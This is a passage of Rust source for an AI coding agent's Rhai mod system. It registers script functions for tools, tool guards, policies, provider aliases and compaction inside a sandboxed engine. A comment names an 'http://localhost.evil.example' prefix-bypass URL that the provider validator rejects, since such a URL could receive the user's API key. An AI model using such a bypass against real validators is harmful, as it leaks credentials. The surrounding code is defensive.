                        tracing::warn!(target: "codesmith_mods", "tool-call transform: {e}");
                        HandlerOutcome::Continue
                    }
                }
            } else {
                tracing::warn!(
                    target: "codesmith_mods",
                    "tool-call transform requires an `input` field"
                );
                HandlerOutcome::Continue
            }
        }
        ExtensionEvent::ProviderRequestError(cur) => {
            // `transform(#{ retry: false })` gives up;
            // `transform(#{ retry: true, delay_ms: 5000 })` rewrites the
            // backoff or forces a retry past the default budget (the
            // engine caps forced retries). A missing `retry` field is a mod
            // bug — warn and keep the default plan.
            let Some(retry) = map_field_bool(&map, "retry") else {
                tracing::warn!(
                    target: "codesmith_mods",
                    "provider-request-error transform requires a boolean `retry` field"
                );
                return HandlerOutcome::Continue;
            };
            let plan = if retry {
                let delay_ms = map
                    .get("delay_ms")
                    .and_then(|d| d.clone().try_cast::<i64>())
                    .map(|ms| ms.max(0) as u64)
                    .unwrap_or(match cur.plan {
                        RetryPlan::Retry { delay_ms } => delay_ms,
                        RetryPlan::GiveUp => 0,
                    });
                RetryPlan::Retry { delay_ms }
            } else {
                RetryPlan::GiveUp
            };
            HandlerOutcome::Transform(ExtensionEvent::ProviderRequestError(
                ProviderRequestErrorEvent {
                    failure: ProviderFailure {
                        category: cur.failure.category.clone(),
                        message: cur.failure.message.clone(),
                    },
                    attempt: cur.attempt,
                    plan,
                },
            ))
        }
        // Emit/Serial seams are non-transformable: ignore the transform.
        _ => HandlerOutcome::Continue,
    }
}

// === Engine construction + natives ==========================================

fn script_error(msg: impl Into<String>) -> Box<rhai::EvalAltResult> {
    rhai::EvalAltResult::ErrorRuntime(Dynamic::from(msg.into()), rhai::Position::NONE).into()
}

/// Tool names must survive the host registry's fail-closed chokepoint
/// (`^[a-zA-Z0-9_-]{1,64}$`) — reject at capture so a broken mod fails its
/// load instead of silently swapping its tool for a `FailClosedTool`.
fn valid_tool_name(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= 64
        && name
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'-')
}

/// Register the mod-facing native functions on `engine`, capturing
/// registrations into `cell` and baking `kv` in for `mod_state_*`. The
/// message-projection hub (with the mod's own id) is baked into
/// `projection_state` so reads are mod-namespaced without a ctx round-trip.
fn register_natives(
    engine: &mut rhai::Engine,
    kv: &ModKvStore,
    cell: &RegistrationCell,
    mod_id: &str,
    hub: codesmith_agent::extension::MessageProjectionHubArc,
) {
    // on(event, callback)
    let cell_on = Arc::clone(cell);
    engine.register_fn(
        "on",
        move |event: &str, callback: rhai::FnPtr| -> Result<(), Box<rhai::EvalAltResult>> {
            match event_kind_from_name(event) {
                Some(kind) => {
                    cell_on
                        .lock()
                        .expect("mod registration cell poisoned")
                        .push(ScriptRegistration::Handler { kind, callback });
                    Ok(())
                }
                None => Err(script_error(format!(
                    "on(): unknown event name '{event}' (see docs/MODS.md for the event names)"
                ))),
            }
        },
    );

    // on_event(kind, callback) — the general-agent-aligned registration: emit
    // listeners and serial vetoes only. The gate reads the contract
    // (`ExtensionEventKind::dispatch_mode`), so a waterfall kind fails
    // the mod's load here — its transform fold is the `on()` surface,
    // its deny floor is `register_guard`; on_event is the general-agent-portable
    // subset, not a second waterfall channel. The registration itself is
    // identical to `on`: same Handler cell entry, same `on_variant`
    // replay (Script origin, Global scope stamped by the load path).
    let cell_on_event = Arc::clone(cell);
    engine.register_fn(
        "on_event",
        move |event: &str, callback: rhai::FnPtr| -> Result<(), Box<rhai::EvalAltResult>> {
            let kind = event_kind_from_name(event).ok_or_else(|| {
                script_error(format!(
                    "on_event(): unknown event name '{event}' (see docs/MODS.md for the event names)"
                ))
            })?;
            if matches!(kind.dispatch_mode(), DispatchMode::Waterfall { .. }) {
                return Err(script_error(format!(
                    "on_event(): '{event}' dispatches waterfall — waterfall seams are not open \
                     to on_event (use on() for the transform chain, register_guard for \
                     deny-only tool policy)"
                )));
            }
            cell_on_event
                .lock()
                .expect("mod registration cell poisoned")
                .push(ScriptRegistration::Handler { kind, callback });
            Ok(())
        },
    );

    // register_tool(spec_map, callback)
    let cell_tool = Arc::clone(cell);
    engine.register_fn(
        "register_tool",
        move |spec: rhai::Map, callback: rhai::FnPtr| -> Result<(), Box<rhai::EvalAltResult>> {
            let name = spec
                .get("name")
                .and_then(|d| d.clone().try_cast::<String>())
                .ok_or_else(|| {
                    script_error("register_tool(): spec must include a string `name`")
                })?;
            if !valid_tool_name(&name) {
                return Err(script_error(format!(
                    "register_tool(): tool name {name:?} must match [a-zA-Z0-9_-] and be 1-64 chars"
                )));
            }
            let description = spec
                .get("description")
                .and_then(|d| d.clone().try_cast::<String>())
                .ok_or_else(|| {
                    script_error("register_tool(): spec must include a string `description`")
                })?;
            let schema = match spec.get("schema") {
                Some(d) => dynamic_to_json(d).map_err(script_error)?,
                None => serde_json::json!({"type": "object"}),
            };
            {
                let mut cell_ref = cell_tool.lock().expect("mod registration cell poisoned");
                if cell_ref.iter().any(|reg| {
                    matches!(reg, ScriptRegistration::ReplaceTool { name: n, .. } if *n == name)
                }) {
                    return Err(script_error(format!(
                        "register_tool(): this mod already REPLACES tool {name:?} \
                         — register_tool and replace_tool cannot target one name"
                    )));
                }
                cell_ref.push(ScriptRegistration::Tool {
                    name,
                    description,
                    schema,
                    callback,
                });
            }
            Ok(())
        },
    );

    // replace_tool(spec_map, callback) — substitute the execution of an
    // already-registered tool (general-agent pattern d: wrap/delegate the incumbent).
    // `name` is mandatory; optional `description` / `schema` overrides are
    // model-visible only — the incumbent's capabilities/approval ladder
    // stays (a replacement can never relax an approval gate). Resolved at
    // host registry assembly: a target missing from the current surface is
    // a warning there (surfaces are mode-dependent), not a load error.
    let cell_replace = Arc::clone(cell);
    engine.register_fn(
        "replace_tool",
        move |spec: rhai::Map, callback: rhai::FnPtr| -> Result<(), Box<rhai::EvalAltResult>> {
            let name = spec
                .get("name")
                .and_then(|d| d.clone().try_cast::<String>())
                .ok_or_else(|| script_error("replace_tool(): spec must include a string `name`"))?;
            if !valid_tool_name(&name) {
                return Err(script_error(format!(
                    "replace_tool(): tool name {name:?} must match [a-zA-Z0-9_-] and be 1-64 chars"
                )));
            }
            let description = match spec.get("description") {
                Some(d) => match d.clone().try_cast::<String>() {
                    Some(s) => Some(s),
                    None => {
                        return Err(script_error(
                            "replace_tool(): `description` override must be a string",
                        ));
                    }
                },
                None => None,
            };
            let schema = match spec.get("schema") {
                Some(d) => {
                    let json = dynamic_to_json(d).map_err(script_error)?;
                    if json.get("type").and_then(|v| v.as_str()) != Some("object") {
                        return Err(script_error(
                            "replace_tool(): `schema` override must be object-rooted \
                             ({\"type\": \"object\", ...})",
                        ));
                    }
                    Some(json)
                }
                None => None,
            };
            {
                let mut cell_ref = cell_replace.lock().expect("mod registration cell poisoned");
                if cell_ref.iter().any(
                    |reg| matches!(reg, ScriptRegistration::Tool { name: n, .. } if *n == name),
                ) {
                    return Err(script_error(format!(
                        "replace_tool(): this mod already registers a NEW tool named {name:?} \
                         — register_tool and replace_tool cannot target one name"
                    )));
                }
                cell_ref.push(ScriptRegistration::ReplaceTool {
                    name,
                    description,
                    schema,
                    callback,
                });
            }
            Ok(())
        },
    );

    // register_command(name, description, callback)
    let cell_cmd = Arc::clone(cell);
    engine.register_fn(
        "register_command",
        move |name: &str, description: &str, callback: rhai::FnPtr| -> Result<(), Box<rhai::EvalAltResult>> {
            if !valid_tool_name(name) {
                return Err(script_error(format!(
                    "register_command(): command name {name:?} must match [a-zA-Z0-9_-] and be 1-64 chars"
                )));
            }
            cell_cmd
                .lock()
                .expect("mod registration cell poisoned")
                .push(ScriptRegistration::Command {
                    name: name.to_string(),
                    description: description.to_string(),
                    callback,
                });
            Ok(())
        },
    );

    // disable_command(name) — suppress a builtin slash command. Disabling
    // targets the builtin layer only: user commands and mod-registered
    // commands of the same name still dispatch (layering user > mod >
    // builtin). The name is stored opaquely here; the host resolves it
    // against its builtin table and warns on unknowns.
    let cell_disable = Arc::clone(cell);
    engine.register_fn(
        "disable_command",
        move |name: &str| -> Result<(), Box<rhai::EvalAltResult>> {
            if !valid_tool_name(name) {
                return Err(script_error(format!(
                    "disable_command(): command name {name:?} must match [a-zA-Z0-9_-] and be 1-64 chars"
                )));
            }
            cell_disable
                .lock()
                .expect("mod registration cell poisoned")
                .push(ScriptRegistration::DisableCommand {
                    name: name.to_string(),
                });
            Ok(())
        },
    );

    // register_prompt_section(id, text) — route B: append a named,
    // append-only section to the base system prompt. Sections register at
    // mod load and are session-stable (prefix-cache discipline); an
    // explicit before-agent-start whole-prompt replacement still wins.
    // Validated here so a bad section fails the mod's load.
    let cell_section = Arc::clone(cell);
    engine.register_fn(
        "register_prompt_section",
        move |id: &str, text: String| -> Result<(), Box<rhai::EvalAltResult>> {
            if let Err(e) = crate::runner::validate_prompt_section(id, &text) {
                return Err(script_error(e.to_string()));
            }
            cell_section
                .lock()
                .expect("mod registration cell poisoned")
                .push(ScriptRegistration::PromptSection {
                    id: id.to_string(),
                    text,
                });
            Ok(())
        },
    );

    // register_skill(spec_map) — route B: contribute an in-memory skill to
    // the session catalogue (system-prompt `## Skills` block, `/skills`,
    // `load_skill` by name). `#{ name: "commit-helper", description:
    // "...", body: "...", when_to_use: "..." }` — `when_to_use` optional.
    // Validated at capture so a bad skill fails the mod's load; the
    // filesystem catalogue wins over a registered name at merge time.
    let cell_skill = Arc::clone(cell);
    engine.register_fn(
        "register_skill",
        move |spec: rhai::Map| -> Result<(), Box<rhai::EvalAltResult>> {
            let name = spec
                .get("name")
                .and_then(|d| d.clone().try_cast::<String>())
                .ok_or_else(|| {
                    script_error("register_skill(): spec must include a string `name`")
                })?;
            let description = spec
                .get("description")
                .and_then(|d| d.clone().try_cast::<String>())
                .ok_or_else(|| {
                    script_error("register_skill(): spec must include a string `description`")
                })?;
            let body = spec
                .get("body")
                .and_then(|d| d.clone().try_cast::<String>())
                .ok_or_else(|| {
                    script_error("register_skill(): spec must include a string `body`")
                })?;
            let when_to_use = spec
                .get("when_to_use")
                .and_then(|d| d.clone().try_cast::<String>());
            if let Err(e) = crate::runner::validate_skill_registration(&name, &description, &body) {
                return Err(script_error(e.to_string()));
            }
            cell_skill
                .lock()
                .expect("mod registration cell poisoned")
                .push(ScriptRegistration::Skill {
                    name,
                    description,
                    body,
                    when_to_use,
                });
            Ok(())
        },
    );

    // register_loop(entry) — declare this mod a turn-loop host: the `rhai`
    // turn executor (config `turn_executor = "rhai"`) calls the named
    // top-level fn once per turn as `fn <entry>() { ... }`; the host
    // capability calls (llm_request, run_tools, cancelled, note) are global
    // functions the loop engine registers. The entry's existence as a named
    // fn is validated after compile in `load_source` (natives register
    // before the AST exists). This registration is not replayed at
    // configure — the executor consumes it directly.
    let cell_loop = Arc::clone(cell);
    engine.register_fn(
        "register_loop",
        move |entry: &str| -> Result<(), Box<rhai::EvalAltResult>> {
            let mut cell = cell_loop.lock().expect("mod registration cell poisoned");
            if cell
                .iter()
                .any(|r| matches!(r, ScriptRegistration::Loop { .. }))
            {
                return Err(script_error(
                    "register_loop(): a mod declares at most one loop entry",
                ));
            }
            cell.push(ScriptRegistration::Loop {
                entry: entry.to_string(),
            });
            Ok(())
        },
    );

    // register_compaction_strategy(name, spec_map) — declare this mod a
    // compaction-strategy host: config `[compaction] strategy = "<name>"`
    // selects it. The spec's `trigger` / `plan` closures own the *decisions*
    // (when to compact, how much to keep, summary directives); the host owns
    // the *effects* and the immune zone (tool-call/result pairing, the
    // system-prompt prefix, append-only storage, the summary LLM call, the
    // circuit breaker — see docs/MODS.md). Captured at load; a duplicate
    // name within this mod fails the load. Not replayed at `configure` —
    // the compaction engine consumes the registration directly.
    let cell_strategy = Arc::clone(cell);
    engine.register_fn(
        "register_compaction_strategy",
        move |name: &str, spec: rhai::Map| -> Result<(), Box<rhai::EvalAltResult>> {
            if name.is_empty()
                || name.len() > 64
                || !name
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'-')
            {
                return Err(script_error(format!(
                    "register_compaction_strategy(): name {name:?} must match [a-zA-Z0-9_-] and be 1-64 chars"
                )));
            }
            let missing = |field: &str| {
                script_error(format!(
                    "register_compaction_strategy(): spec must include a `{field}` closure"
                ))
            };
            let trigger = spec
                .get("trigger")
                .cloned()
                .and_then(|d| d.try_cast::<rhai::FnPtr>())
                .ok_or_else(|| missing("trigger"))?;
            let plan = spec
                .get("plan")
                .cloned()
                .and_then(|d| d.try_cast::<rhai::FnPtr>())
                .ok_or_else(|| missing("plan"))?;
            let mut cell = cell_strategy.lock().expect("mod registration cell poisoned");
            if cell.iter().any(|reg| {
                matches!(reg, ScriptRegistration::CompactionStrategy { name: n, .. } if n == name)
            }) {
                return Err(script_error(format!(
                    "register_compaction_strategy(): name {name:?} already registered in this mod — pick a new name"
                )));
            }
            cell.push(ScriptRegistration::CompactionStrategy {
                name: name.to_string(),
                trigger,
                plan,
            });
            Ok(())
        },
    );

    // register_sweep_rule(name, spec_map) — declare a micro-compaction
    // sweep rule ("sweep before move"): the compiled `eligible` closure
    // decides which old tool results a pass may clear; `placeholder` (+
    // optional keep_head_chars / keep_tail_chars) is what a swept result
    // collapses to. The host owns the clearing primitive — replacement
    // execution, byte accounting, idempotence, the time/byte trigger
    // cadence, pairing. Loading a rule IS the switch: an opt-in mod that
    // registers one changes micro-compaction's behavior the moment it
    // loads (docs/MODS.md). Captured at load; duplicate name within this
    // mod fails. Not replayed at `configure` — the micro-compaction pass
    // consumes the registration directly.
    let cell_sweep = Arc::clone(cell);
    engine.register_fn(
        "register_sweep_rule",
        move |name: &str, spec: rhai::Map| -> Result<(), Box<rhai::EvalAltResult>> {
            if name.is_empty()
                || name.len() > 64
                || !name
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'-')
            {
                return Err(script_error(format!(
                    "register_sweep_rule(): name {name:?} must match [a-zA-Z0-9_-] and be 1-64 chars"
                )));
            }
            let eligible = spec
                .get("eligible")
                .cloned()
                .and_then(|d| d.try_cast::<rhai::FnPtr>())
                .ok_or_else(|| {
                    script_error(
                        "register_sweep_rule(): spec must include an `eligible` closure",
                    )
                })?;
            let placeholder = spec
                .get("placeholder")
                .cloned()
                .and_then(|d| d.try_cast::<String>())
                .ok_or_else(|| {
                    script_error(
                        "register_sweep_rule(): spec must include a string `placeholder`",
                    )
                })?;
            if placeholder.chars().count() > 512 {
                return Err(script_error(
                    "register_sweep_rule(): placeholder exceeds 512 chars",
                ));
            }
            let knob = |field: &str| -> Result<usize, Box<rhai::EvalAltResult>> {
                match spec.get(field).cloned() {
                    None => Ok(0),
                    Some(d) if d.is_unit() => Ok(0),
                    Some(v) => v
                        .try_cast::<rhai::INT>()
                        .filter(|n| *n >= 0)
                        .map(|n| n.min(64 * 1024) as usize)
                        .ok_or_else(|| {
                            script_error(format!(
                                "register_sweep_rule(): `{field}` must be a non-negative integer"
                            ))
                        }),
                }
            };
            let keep_head_chars = knob("keep_head_chars")?;
            let keep_tail_chars = knob("keep_tail_chars")?;
            let mut cell = cell_sweep.lock().expect("mod registration cell poisoned");
            if cell.iter().any(|reg| {
                matches!(reg, ScriptRegistration::SweepRule { name: n, .. } if n == name)
            }) {
                return Err(script_error(format!(
                    "register_sweep_rule(): name {name:?} already registered in this mod — pick a new name"
                )));
            }
            cell.push(ScriptRegistration::SweepRule {
                name: name.to_string(),
                eligible,
                placeholder,
                keep_head_chars,
                keep_tail_chars,
            });
            Ok(())
        },
    );

    // register_guard(callback) — route B (1.2 alignment): a deny-only tool
    // guard (the general agent's `ctx.tools.guard()`). The closure takes the tool-call
    // payload (`|e|` — `#{kind, id, name, input}`, same shape as a
    // `tool-call` handler's payload); returning a string denies the call
    // with that reason, anything else abstains. There is no allow or
    // transform vocabulary by design — a denial maps to a
    // chain-short-circuiting Block, so listener order can never resurrect
    // a denied call, and the block reason is attributed
    // `guard (mod: <id>)`. A closure error at evaluation time abstains
    // with a `tracing` warn (same fail-open policy as handler errors).
    let cell_guard = Arc::clone(cell);
    engine.register_fn(
        "register_guard",
        move |callback: rhai::FnPtr| -> Result<(), Box<rhai::EvalAltResult>> {
            cell_guard
                .lock()
                .expect("mod registration cell poisoned")
                .push(ScriptRegistration::Guard { callback });
            Ok(())
        },
    );

    // register_policy(kind, config_map) — the "policy in script, effects
    // in host" surface: pure data knobs for a host mechanism (see
    // `codesmith_agent::policy`). `register_policy("shell-output", #{
    // max_output_size: 20000 })`. Unknown kind names fail the mod's load
    // (fail loud); config values are validated by the owning mechanism at
    // read time (bad values warn + fall back to compiled defaults).
    let cell_policy = Arc::clone(cell);
    engine.register_fn(
        "register_policy",
        move |kind: &str, config: rhai::Map| -> Result<(), Box<rhai::EvalAltResult>> {
            let parsed = codesmith_agent::policy::PolicyKind::from_kebab_name(kind)
                .ok_or_else(|| {
                    script_error(format!(
                        "register_policy(): unknown policy kind {kind:?} (known kinds: see docs/MODS.md)"
                    ))
                })?;
            let value = dynamic_to_json(&rhai::Dynamic::from(config))
                .map_err(|e| script_error(format!("register_policy(): config not JSON-compatible: {e}")))?;
            if !value.is_object() {
                return Err(script_error(
                    "register_policy(): config must be a map (#{ ... })",
                ));
            }
            cell_policy
                .lock()
                .expect("mod registration cell poisoned")
                .push(ScriptRegistration::Policy {
                    kind: parsed,
                    config: value,
                });
            Ok(())
        },
    );

    // register_provider(spec_map) — route A: declarative provider alias.
    // `#{ id: "my-gw", kind: "openai", base_url: "...", default_model: "...",
    //    headers: #{ "X-Gateway": "acme" } }`.
    // Script mods cannot implement `LlmClient` (no async/net by design), so
    // a mod's provider is an alias onto a builtin factory with config
    // overrides. Validation fails loud at capture: unknown `kind`, an `id`
    // that shadows a builtin, or non-string header values fail the mod's
    // load instead of surfacing at the first client build. `kind` must name
    // a builtin (aliasing another mod's custom provider is not supported in
    // v1); `api_key` is deliberately not accepted — secrets live in config,
    // not scripts.
    let cell_prov = Arc::clone(cell);
    engine.register_fn(
        "register_provider",
        move |spec: rhai::Map| -> Result<(), Box<rhai::EvalAltResult>> {
            let id = spec
                .get("id")
                .and_then(|d| d.clone().try_cast::<String>())
                .ok_or_else(|| {
                    script_error("register_provider(): spec must include a string `id`")
                })?;
            if !valid_tool_name(&id) {
                return Err(script_error(format!(
                    "register_provider(): provider id {id:?} must match [a-zA-Z0-9_-] and be 1-64 chars"
                )));
            }
            if matches!(ProviderId::from(id.as_str()), ProviderId::Builtin(_)) {
                return Err(script_error(format!(
                    "register_provider(): id {id:?} shadows a builtin provider kind; pick another id"
                )));
            }
            let kind = spec
                .get("kind")
                .and_then(|d| d.clone().try_cast::<String>())
                .ok_or_else(|| {
                    script_error(
                        "register_provider(): spec must include a string `kind` naming the \
                         builtin provider to alias (e.g. \"openai\")",
                    )
                })?;
            let target = ProviderId::from(kind.as_str());
            if !matches!(target, ProviderId::Builtin(_)) {
                return Err(script_error(format!(
                    "register_provider(): kind {kind:?} is not a builtin provider (aliases must \
                     target a builtin; see docs/MODS.md)"
                )));
            }
            let base_url = spec
                .get("base_url")
                .and_then(|d| d.clone().try_cast::<String>());
            // The alias factory sends the user's api_key and full prompts
            // to this URL — refuse anything but https or a loopback http
            // endpoint (local gateways: Ollama, vLLM, LM Studio) at
            // capture time. `validate_alias_base_url` is the canonical
            // check (shared with `ProviderAlias::into_factory`); its exact
            // host match closes the `http://localhost.evil.example`
            // prefix bypass.
            if let Some(url) = &base_url
                && let Err(err) = codesmith_agent::provider::validate_alias_base_url(url)
            {
                return Err(script_error(format!("register_provider(): {err}")));
            }
            let default_model = spec
                .get("default_model")
                .and_then(|d| d.clone().try_cast::<String>());
            let http_headers = match spec.get("headers").and_then(|d| d.clone().try_cast::<rhai::Map>())
            {
                None => None,
                Some(map) => {
                    let mut headers = std::collections::HashMap::new();
                    for (key, value) in map {
                        let value = value.try_cast::<String>().ok_or_else(|| {
                            script_error(format!(
                                "register_provider(): headers[{:?}] must be a string",
                                key
                            ))
                        })?;
                        // Validation fails loud at capture (the site this
                        // block's doc names): header names/values are
                        // replayed verbatim into the alias factory's HTTP
                        // client, so reject anything that could corrupt a
                        // request — empty/oversized names, non-graphical
                        // bytes, or CR/LF/control characters in values.
                        if key.is_empty()
                            || key.len() > 256
                            || !key.bytes().all(|b| b.is_ascii_graphic())
                            || value.len() > 8 * 1024
                            || value
                                .bytes()
                                .any(|b| b == b'\r' || b == b'\n' || !(b.is_ascii_graphic() || b == b' '))
                        {
                            return Err(script_error(format!(
                                "register_provider(): header {:?} has an invalid name or value",
                                key
                            )));
                        }
                        headers.insert(key.to_string(), value);
                    }
                    Some(headers)
                }
            };
            cell_prov
                .lock()
                .expect("mod registration cell poisoned")
                .push(ScriptRegistration::Provider {
                    id,
                    target,
                    base_url,
                    default_model,
                    http_headers,
                });
            Ok(())
        },
    );

    // mod_state_get / mod_state_set — per-mod persistent KV.
    let kv_get = kv.clone();
    engine.register_fn("mod_state_get", move |key: &str| -> Dynamic {
        match kv_get.get(key) {
            Some(v) => json_to_dynamic(&v),
            None => Dynamic::UNIT, // Rhai `??` default operator applies to unit
        }
    });
    let kv_set = kv.clone();
    engine.register_fn(
        "mod_state_set",
        move |key: &str, value: Dynamic| -> Result<(), Box<rhai::EvalAltResult>> {
            let json = dynamic_to_json(&value).map_err(script_error)?;
            kv_set.set(key, json);
            Ok(())
        },
    );

    // mod_log / now_ms
    engine.register_fn("mod_log", |msg: &str| {
        tracing::info!(target: "codesmith_mods", "{msg}");
    });
    engine.register_fn("now_ms", || -> i64 {
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_millis() as i64)
            .unwrap_or(0)
    });

    // register_message_projection(key, init, fold) — a session-log fold the
    // host maintains: every transcript mutation folds through `fold(state,
    // message)`, and the state is rebuilt from the log on session reload
    // (event-sourcing projection). `state`/`init` are plain values (JSON
    // round-trip), `message` is the wire-format message map. A duplicate key
    // within this mod fails the load (pick a new key — states are not
    // migratable); a fold error at runtime drops the projection (logged),
    // never the turn.
    let cell_proj = Arc::clone(cell);
    engine.register_fn(
        "register_message_projection",
        move |key: &str,
              init: Dynamic,
              fold: rhai::FnPtr|
              -> Result<(), Box<rhai::EvalAltResult>> {
            if key.is_empty()
                || key.len() > 64
                || !key
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'-')
            {
                return Err(script_error(format!(
                    "register_message_projection(): key {key:?} must match [a-zA-Z0-9_-] and be 1-64 chars"
                )));
            }
            let init = dynamic_to_json(&init).map_err(script_error)?;
            let mut cell = cell_proj.lock().expect("mod registration cell poisoned");
            if cell.iter().any(|reg| {
                matches!(reg, ScriptRegistration::MessageProjection { key: k, .. } if k == key)
            }) {
                return Err(script_error(format!(
                    "register_message_projection(): key {key:?} already registered in this mod — pick a new key"
                )));
            }
            cell.push(ScriptRegistration::MessageProjection {
                key: key.to_string(),
                init,
                fold,
            });
            Ok(())
        },
    );

    // projection_state(key) — read this mod's projection state (the value
    // as of the last fold). Missing key is a script error (fail loud: read
    // what you registered).
    let hub_read = Arc::clone(&hub);
    let reader_mod = mod_id.to_string();
    engine.register_fn(
        "projection_state",
        move |key: &str| -> Result<Dynamic, Box<rhai::EvalAltResult>> {
            hub_read
                .state(&reader_mod, key)
                .map(|v| json_to_dynamic(&v))
                .ok_or_else(|| {
                    script_error(format!(
                        "projection_state(): no projection {key:?} registered by this mod"
                    ))
                })
        },
    );

    // Control-value constructors.
    engine.register_fn("proceed", || control_value("proceed", Dynamic::UNIT));
    engine.register_fn("block", |reason: &str| {
        control_value("block", Dynamic::from(reason.to_string()))
    });
    engine.register_fn("cancel", |reason: &str| {
        control_value("cancel", Dynamic::from(reason.to_string()))
    });
    engine.register_fn("transform", |fields: rhai::Map| {
        control_value("transform", Dynamic::from(fields))
    });
    engine.register_fn("ok", |value: Dynamic| control_value("ok", value));
    engine.register_fn("err", |msg: &str| {
        control_value("err", Dynamic::from(msg.to_string()))
    });
    engine.register_fn("message", |msg: &str| {
        control_value("message", Dynamic::from(msg.to_string()))
    });
    engine.register_fn("send", |msg: &str| {
        control_value("send", Dynamic::from(msg.to_string()))
    });
    // `delegate()` — run the replaced tool's incumbent with the (post-
    // waterfall) input verbatim; `delegate(#{...})` — run it with the
    // rewritten input. Valid only as a `replace_tool` callback return.
    engine.register_fn("delegate", || control_value("delegate", Dynamic::UNIT));
    engine.register_fn("delegate", |fields: rhai::Map| {
        control_value("delegate", Dynamic::from(fields))
    });
}

// === RhaiMod ================================================================

/// A script mod: implements the same `Extension` contract as compiled-in /
/// dylib extensions, so `ExtensionRunner::load(&rhai_mod)` needs zero runner
/// changes.
pub struct RhaiMod {
    metadata: ExtensionMetadata,
    pub(crate) runtime: Arc<ScriptRuntime>,
    pub(crate) registrations: Vec<ScriptRegistration>,
    /// The mod's KV + the host's projection hub, retained so
    /// [`RhaiMod::engine_for_loop`] can rebuild the native surface on a
    /// fresh engine (the shared runtime engine cannot carry per-turn
    /// loop-capability state).
    pub(crate) kv: ModKvStore,
    pub(crate) hub: codesmith_agent::extension::MessageProjectionHubArc,
}

impl RhaiMod {
    /// Compile + run the mod's entry script once, capturing registrations.
    /// `kv` is the mod's persistent store (baked into the engine natives);
    /// `hub` is the host's message-projection hub (baked into
    /// `projection_state` reads — same `Arc` the engine folds through).
    pub fn load(
        discovered: &DiscoveredMod,
        kv: ModKvStore,
        hub: codesmith_agent::extension::MessageProjectionHubArc,
    ) -> Result<Self, ExtensionError> {
        let source = std::fs::read_to_string(&discovered.entry_path).map_err(|e| {
            ExtensionError::Load(format!(
                "read mod entry {}: {e}",
                discovered.entry_path.display()
            ))
        })?;
        Self::load_source(
            &discovered.id,
            &discovered.name,
            &discovered.version,
            source,
            kv,
            hub,
        )
    }

    /// Compile + run an in-memory source (the builtin-mod path — embedded
    /// `include_str!` scripts never touch the disk).
    pub fn load_source(
        id: &str,
        name: &str,
        version: &str,
        source: String,
        kv: ModKvStore,
        hub: codesmith_agent::extension::MessageProjectionHubArc,
    ) -> Result<Self, ExtensionError> {
        let mut engine = rhai::Engine::new();
        engine
            .set_max_operations(MAX_OPERATIONS)
            .set_max_call_levels(MAX_CALL_LEVELS)
            .set_max_string_size(MAX_STRING_SIZE)
            .set_max_array_size(MAX_ARRAY_SIZE)
            .set_max_map_size(MAX_MAP_SIZE);
        // No file-module resolver is installed, and no fs/net/process
        // natives are registered: absence is the sandbox (plan §三.4).

        let cell: RegistrationCell = Arc::new(Mutex::new(Vec::new()));
        register_natives(&mut engine, &kv, &cell, id, hub.clone());

        let ast = engine
            .compile(&source)
            .map_err(|e| ExtensionError::Load(format!("compile {}: {e}", id)))?;
        engine
            .run_ast(&ast)
            .map_err(|e| ExtensionError::Load(format!("run {}: {e}", id)))?;

        let registrations =
            std::mem::take(&mut *cell.lock().expect("mod registration cell poisoned"));
        // `register_loop` validation (post-compile — natives register before
        // the AST exists): the declared entry must be a named top-level fn
        // (the loop executor calls it with no arguments).
        for reg in &registrations {
            if let ScriptRegistration::Loop { entry } = reg
                && !ast.iter_functions().any(|f| f.name == *entry)
            {
                return Err(ExtensionError::Load(format!(
                    "run {id}: register_loop(): no named fn '{entry}' — declare \
                     `fn {entry}() {{ ... }}` at the top level"
                )));
            }
        }
        Ok(Self {
            metadata: ExtensionMetadata::from_strings(
                id.to_string(),
                name.to_string(),
                version.to_string(),
            ),
            runtime: Arc::new(ScriptRuntime {
                engine: Arc::new(engine),
                ast: Arc::new(ast),
            }),
            registrations,
            kv: kv.clone(),
            hub,
        })
    }

    /// The captured registrations (for introspection / tests).
    pub fn registrations(&self) -> &[ScriptRegistration] {
        &self.registrations
    }

    /// The mod's compiled AST (the loop executor calls its entry fn
    /// against a fresh engine built by [`Self::engine_for_loop`]).
    #[must_use]
    pub fn loop_ast(&self) -> rhai::AST {
        (*self.runtime.ast).clone()
    }

    /// The loop entry this mod declared, if any (`register_loop("main")`).
    /// The `rhai` turn executor resolves its script through this.
    #[must_use]
    pub fn loop_entry(&self) -> Option<&str> {
        self.registrations.iter().find_map(|reg| match reg {
            ScriptRegistration::Loop { entry } => Some(entry.as_str()),
            _ => None,
        })
    }

    /// The compaction strategy this mod registered under `name`, if any
    /// (`register_compaction_strategy`). The host's compaction engine
    /// resolves its configured strategy through this (via
    /// [`ExtensionRunner::compaction_strategy`](crate::ExtensionRunner::compaction_strategy)).
    #[must_use]
    pub fn compaction_strategy(&self, name: &str) -> Option<ScriptCompactionStrategy> {
        self.registrations.iter().find_map(|reg| match reg {
            ScriptRegistration::CompactionStrategy {
                name: n,
                trigger,
                plan,
            } if n == name => Some(ScriptCompactionStrategy {
                name: n.clone(),
                mod_id: self.metadata.id.to_string(),
                runtime: Arc::clone(&self.runtime),
                trigger: trigger.clone(),
                plan: plan.clone(),
            }),
            _ => None,
        })
    }

    /// Every compaction-strategy name this mod registered (observability —
    /// `/mods list` and the unknown-strategy diagnostic).
    pub fn compaction_strategy_names(&self) -> Vec<String> {
        self.registrations
            .iter()
            .filter_map(|reg| match reg {
                ScriptRegistration::CompactionStrategy { name, .. } => Some(name.clone()),
                _ => None,
            })
            .collect()
    }

    /// The registered tool names this mod replaces (`replace_tool` targets).
    /// A target that names no registered tool is a silent no-op (missing
    /// targets warn, they do not fail the load), so tests pin the binding
    /// against the catalog's canonical names.
    #[must_use]
    pub fn replacement_targets(&self) -> Vec<String> {
        self.registrations
            .iter()
            .filter_map(|reg| match reg {
                ScriptRegistration::ReplaceTool { name, .. } => Some(name.clone()),
                _ => None,
            })
            .collect()
    }

    /// The sweep rules this mod registered (`register_sweep_rule`), in
    /// registration order — the host's micro-compaction pass resolves its
    /// rule set through this (via
    /// [`ExtensionRunner::sweep_rules`](crate::ExtensionRunner::sweep_rules)).
    #[must_use]
